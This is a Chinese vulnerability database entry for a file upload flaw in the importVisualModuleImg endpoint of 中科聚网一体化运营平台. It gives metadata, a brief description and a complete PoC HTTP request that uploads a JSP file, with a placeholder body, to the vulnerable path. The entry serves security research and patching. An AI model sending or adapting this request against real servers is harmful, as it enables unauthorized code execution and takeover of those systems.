---
title: 中科聚网一体化运营平台 importVisualModuleImg 文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: 中科聚网一体化运营平台
published: '2024-07-10'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/0ac767f8-d613-4c01-ae0b-85de66a51c5a
biupoc_url: https://poc.biu.life/ti/utyPNJ0bRgJ4JOITH6CjekBP1eJ68uaupjRrdr-wldxbIBX34mkjPBrQ5XPrcBz2u5YvxglZz4ZAW0bG553RjHHMLzj-PM5PBp4o7OBeFjxV5eqinpliaQrSpO5owBc5Wemn2SU
references:
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E5%8C%97%E4%BA%AC%E4%B8%AD%E7%A7%91%E8%81%9A%E7%BD%91/%E5%8C%97%E4%BA%AC%E4%B8%AD%E7%A7%91%E8%81%9A%E7%BD%91%E4%B8%80%E4%BD%93%E5%8C%96%E8%BF%90%E8%90%A5%E5%B9%B3%E5%8F%B0importVisualModuleImg%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1814248277961515009
- https://cn-sec.com/archives/2925137.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://www.6cloudtech.com/portal/article/index/id/1325.html
- https://gitea.com/Run0nceEx/POC
- https://blog.csdn.net/alankuo/article/details/148930521
- https://zhuanlan.zhihu.com/p/4249525215
---

# 中科聚网一体化运营平台 importVisualModuleImg 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/utyPNJ0bRgJ4JOITH6CjekBP1eJ68uaupjRrdr-wldxbIBX34mkjPBrQ5XPrcBz2u5YvxglZz4ZAW0bG553RjHHMLzj-PM5PBp4o7OBeFjxV5eqinpliaQrSpO5owBc5Wemn2SU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：中科聚网一体化运营平台
- **收录日期**：2024-07-10
- **PoC 状态**：Public

## 描述

文件上传漏洞发生在应用程序允许用户上传文件的功能中，如果上传功能未能正确地验证和限制上传文件的类型和内容，攻击者可能利用此漏洞上传恶意文件，如包含可执行代码的脚本文件，从而在服务器上执行任意命令，控制或破坏系统。

## PoC

```http
POST /manage/tplresource/importVisualModuleImg?moduleId=2 HTTP/1.1
Host: 
Accept: */*
Accept-Encoding: gzip, deflate
Accept-Language: en
Connection: keep-alive
Content-Length: 198
Content-Type: multipart/form-data; boundary=----9979a3f1-cdb1-43af-af88-a9b48b67cf71
Cookie: JSESSIONID=9438c497-92ad-4800-b821-20602adec4ac; rememberMe=dcOzuzCzFrtr02GhN9IwcsR9v759kvzO9wq/upEQ0jwsU5y/25kFW52CaKmZoRP7pwH979ifBBXB3b+li3PSXwZmxnh+bMgi6kv5vv8WNkNdy1pblj7sPxtwIm71auJPyyOl+aMKAhk/71leMQLpneRk/8f6USYL/acFuWhpjyuVU6oP6YJdIoCKGgdxAiUk;
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.93 Safari/537.36

------9979a3f1-cdb1-43af-af88-a9b48b67cf71
Content-Disposition: form-data; name="file"; filename="tmp.jsp"
Content-Type: multipart/form-data

6666
------9979a3f1-cdb1-43af-af88-a9b48b67cf71--
```

独立文件：[`pocs/2024/2024_中科聚网一体化运营平台-importvisualmoduleimg-文件上传漏洞.http`](../../pocs/2024/2024_中科聚网一体化运营平台-importvisualmoduleimg-文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/0ac767f8-d613-4c01-ae0b-85de66a51c5a
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E5%8C%97%E4%BA%AC%E4%B8%AD%E7%A7%91%E8%81%9A%E7%BD%91/%E5%8C%97%E4%BA%AC%E4%B8%AD%E7%A7%91%E8%81%9A%E7%BD%91%E4%B8%80%E4%BD%93%E5%8C%96%E8%BF%90%E8%90%A5%E5%B9%B3%E5%8F%B0importVisualModuleImg%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1814248277961515009
- https://cn-sec.com/archives/2925137.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://www.6cloudtech.com/portal/article/index/id/1325.html
- https://gitea.com/Run0nceEx/POC
- https://blog.csdn.net/alankuo/article/details/148930521
- https://zhuanlan.zhihu.com/p/4249525215
